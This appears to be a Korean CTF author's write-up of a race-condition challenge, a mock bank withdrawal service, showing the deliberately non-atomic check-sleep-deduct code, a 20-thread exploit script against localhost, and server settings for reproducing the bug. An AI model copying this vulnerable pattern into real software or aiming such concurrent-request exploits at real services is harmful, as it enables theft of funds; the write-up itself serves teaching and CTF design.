---
title: "[WEB] Race Condition - Bank of America 출금"
date: 2026-12-09 10:01:00 +0900
category: Project
subcategory: SOTI CTF
tags: [Web, CTF, Race Condition, 출제]
---

SOTI CTF에 출제한 Race Condition 문제입니다. "Bank of America"를 가장한 간단한 출금 서비스인데, 동시 요청으로 잔액보다 훨씬 많은 돈을 빼낼 수 있습니다.

## 컨셉

- 시작 잔액 1만 원, 1회 출금액도 1만 원 → **정상적으론 딱 한 번만** 출금 성공
- 하지만 누적 출금액이 10만 원에 도달하면 FLAG
- 취약점: TOCTOU(Time-Of-Check to Time-Of-Use) Race Condition

## 취약 지점

출금 처리가 잔액을 **읽고 → 검사하고 → (지연) → 차감**하는 비원자적 구조입니다.

```python
current = balance                 # ① 읽기
if current >= WITHDRAW:            # ② 검사
    time.sleep(RACE_WINDOW)       #    ← race 창
    balance = current - WITHDRAW  # ③ 쓰기 (current 기준이라 동시 요청이 서로 덮어씀)
    withdrawn_total += WITHDRAW
    ok = True
```

②검사와 ③쓰기 사이에 `sleep`이 있어서, 동시에 들어온 요청이 전부 `balance=10000`을 읽고 검사를 통과합니다. `balance = current - WITHDRAW`는 각 요청이 들고 있던 `current`(=10000)로 덮어쓰므로, 10개 요청이 동시에 성공해도 잔액은 0이 아니라 제각각으로 남고 `withdrawn_total`은 10만까지 치솟습니다.

요청 바디의 금액은 무시하고 `WITHDRAW`를 고정했기 때문에, 바디를 조작해 한 방에 빼내는 우회는 막혀 있습니다. **오직 race만이 경로**입니다.

## 의도된 풀이

1. 출금 버튼을 눌러보면 1회만 성공하고 잔액이 0이 됨을 확인
2. `/withdraw`에 **동시에 여러 요청**을 던짐 → 모든 요청이 같은 잔액을 읽고 통과
3. 동시 요청 수를 늘려 `withdrawn_total >= 100000`을 만들면 응답 JSON의 `flag` 필드에 FLAG

검증용 익스플로잇(스레드 20개 동시 발사):

```python
import requests, threading

BASE = "http://localhost:3000"
results = []
requests.post(BASE + "/reset")

def go():
    results.append(requests.post(BASE + "/withdraw").json())

threads = [threading.Thread(target=go) for _ in range(20)]
for t in threads: t.start()
for t in threads: t.join()

for r in results:
    if r.get("flag"):
        print("FLAG:", r["flag"])
        break
```

## 재현의 핵심 - gunicorn 설정

이 문제는 서버 설정이 곧 난이도이자 재현 조건입니다.

- **워커 1개 + 멀티스레드(gthread)** 가 필수
- 워커가 2개 이상이면 프로세스마다 `balance`가 따로 생겨 상태가 깨짐
- 단일 스레드(sync)면 `sleep` 중 다른 요청이 못 끼어들어 race가 재현 안 됨

```
gunicorn --workers 1 --threads 50
```

`RACE_WINDOW`(기본 0.02초)로 창 크기를 조절합니다. 너무 크면 쉬워지고, 0에 가까우면 원격(frp) 환경에서 불안정해집니다.

## 언인텐 방지로 신경 쓴 것

- `/withdraw`는 요청 바디를 안 읽음 → 금액 조작 불가
- `/reset`은 `threading.Lock`으로 원자적 초기화만 → reset으로는 트리거 불가
- FLAG는 `withdrawn_total >= GOAL`일 때 `/withdraw` 응답에만 포함

## FLAG

형식은 `SOTI{...}`, whale 인스턴스별 주입입니다.
